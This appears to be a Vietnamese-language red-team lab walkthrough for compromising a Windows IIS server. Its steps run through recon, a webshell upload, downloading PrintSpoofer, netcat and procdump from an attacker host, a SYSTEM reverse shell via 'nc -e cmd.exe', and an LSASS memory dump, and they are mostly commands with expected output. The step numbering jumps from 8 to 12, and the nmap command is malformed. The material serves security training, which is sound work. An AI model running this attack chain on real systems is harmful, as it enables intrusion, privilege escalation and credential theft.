# 06 — Attack Walkthrough (red team)

```mermaid
flowchart TB
    A["1 Recon nmap"] --> B["2 Discover /app/Default.aspx"]
    B --> C["3 Upload cmdasp.aspx"]
    C --> D["4 RCE iis apppool\\WebPool"]
    D --> E["5 whoami /priv -> SeImpersonate Enabled"]
    E --> F["6 Drop PrintSpoofer + nc + procdump"]
    F --> G["7 PrintSpoofer -> revshell SYSTEM"]
    G --> H["8 procdump lsass.exe -> lsass.dmp"]
```

---

## Bước 1 — Recon

```bash
sudo nmap --top-ports 100 -sS -T4 -Pn –open -oN 10.10.10.20
```

Output kỳ vọng:

```
PORT     STATE SERVICE       VERSION
80/tcp   open  http          Microsoft IIS httpd 10.0
135/tcp  open  msrpc         Microsoft Windows RPC
445/tcp  open  microsoft-ds  Windows Server 2022
3389/tcp open  ms-wbt-server Microsoft Terminal Services
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (WinRM)
```

Kết luận: cổng 80 mở → có web → mục tiêu chính.

## Bước 2 — Phát hiện trang upload

Browse `http://10.10.10.20/` (chỉ có IIS welcome). Thử các đường dẫn phổ biến:

```bash
gobuster dir -u http://10.10.10.20/ -w /usr/share/wordlists/dirb/common.txt -x aspx -t 20
```

Thấy form upload "Document Upload".

## Bước 3 — Upload webshell

Cách 1 — qua trình duyệt: chọn file `payloads/cmdasp.aspx` → bấm Upload → trang trả về link.

Output kỳ vọng:
```
Uploaded: <a href='uploads/cmdasp.aspx'>cmdasp.aspx</a>
```

## Bước 4 — Verify RCE

Browse `http://10.10.10.20/app/uploads/cmdasp.aspx`, nhập `whoami` → Run.

Output kỳ vọng:
```
iis apppool\webpool
```

> Đây là "virtual account" của application pool, không phải user thật. Nó tự động được Windows cấp các privilege đặc biệt.

## Bước 5 — Verify SeImpersonatePrivilege

Trong webshell, nhập `whoami /priv` → Run.

Output kỳ vọng:
```
PRIVILEGES INFORMATION
Privilege Name                Description                                      State
============================= ================================================ ========
SeAssignPrimaryTokenPrivilege Replace a process level token                    Disabled
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process               Disabled
SeAuditPrivilege              Generate security audits                         Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                         Enabled
SeImpersonatePrivilege        Impersonate a client after authentication        Enabled    <-- ĐÂY
SeCreateGlobalPrivilege       Create global objects                            Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set                   Enabled
```

Có dòng `SeImpersonatePrivilege ... Enabled` → **đủ điều kiện** để sử dụng PrintSpoofer.

## Bước 6 — Drop tool về WEB01

Trong webshell, lần lượt chạy:

```cmd
powershell -c "iwr http://10.10.10.50:8000/PrintSpoofer64.exe -OutFile C:\Windows\Temp\ps.exe"
powershell -c "iwr http://10.10.10.50:8000/nc64.exe          -OutFile C:\Windows\Temp\nc.exe"
powershell -c "iwr http://10.10.10.50:8000/procdump64.exe    -OutFile C:\Windows\Temp\pd.exe"
```

Verify:
```cmd
dir C:\Windows\Temp\
```

Mỗi file phải có size hợp lý (PrintSpoofer ~30 KB, nc ~60 KB, procdump ~700 KB).

## Bước 7 — PrintSpoofer → reverse shell SYSTEM

Trên Kali, mở terminal mới (giữ HTTP server chạy):
```bash
nc -lvnp 4444
```

Trong webshell trên WEB01:
```cmd
C:\Windows\Temp\ps.exe -i -c "C:\Windows\Temp\nc.exe 10.10.10.50 4444 -e cmd.exe"
```

Output trên listener Kali:
```
listening on [any] 4444 ...
connect to [10.10.10.50] from (UNKNOWN) [10.10.10.20] 49808
Microsoft Windows [Version 10.0.20348.xxxx]
(c) Microsoft Corporation. All rights reserved.

C:\Windows\system32>whoami
nt authority\system

C:\Windows\system32>hostname
WEB01
```

**Đã chiếm được SYSTEM trên WEB01.**

> **Cơ chế hoạt động của PrintSpoofer**:
> 1. PrintSpoofer dựng RPC server giả mạo trên một local pipe.
> 2. Trigger Print Spooler (chạy như SYSTEM) gọi RPC `RpcRemoteFindFirstPrinterChangeNotificationEx` qua named pipe `\\.\pipe\spoolss`.
> 3. Khi SYSTEM kết nối tới pipe, PrintSpoofer (đang giữ `SeImpersonatePrivilege`) gọi `ImpersonateNamedPipeClient` → có token SYSTEM.
> 4. Dùng `CreateProcessAsUser` spawn `nc.exe` dưới context SYSTEM.

## Bước 8 — Dump LSASS

Trên SYSTEM shell (nc listener Kali):

```cmd
tasklist /svc | findstr /i lsass
```

Output ví dụ:
```
lsass.exe                      720 ...
```

Lưu PID, ví dụ `720`. Dump:

```cmd
C:\Windows\Temp\pd.exe -accepteula -ma 720 C:\Windows\Temp\lsass.dmp
```

Output kỳ vọng:
```
ProcDump v11.0 - Sysinternals process dump utility
...
[xx:xx:xx] Dump 1 initiated: C:\Windows\Temp\lsass.dmp
[xx:xx:xx] Dump 1 writing: Estimated dump file size is 90 MB.
[xx:xx:xx] Dump 1 complete: 90 MB written in 1.2 seconds
```

Verify:
```cmd
dir C:\Windows\Temp\lsass.dmp
```

> Trên Server 2022, `lsass.exe` mặc định KHÔNG bật Protected Process Light (PPL). Nếu PPL bật, procdump sẽ báo `0x80070005 Access Denied` và cần kỹ thuật khác (driver, COM elevation moniker). Đây là điểm sẽ đề cập ở [docs/07](07-defense-detection.md).

## Bước 12 — Tổng kết

Mục tiêu lab đã đạt:

- [x] RCE qua webshell trên IIS với context `IIS APPPOOL\WebPool`.
- [x] Khai thác `SeImpersonatePrivilege` bằng PrintSpoofer → `NT AUTHORITY\SYSTEM`.
- [x] Truy cập và dump LSASS bằng procdump.

→ Chuyển sang [07 — Defense & Detection](07-defense-detection.md)
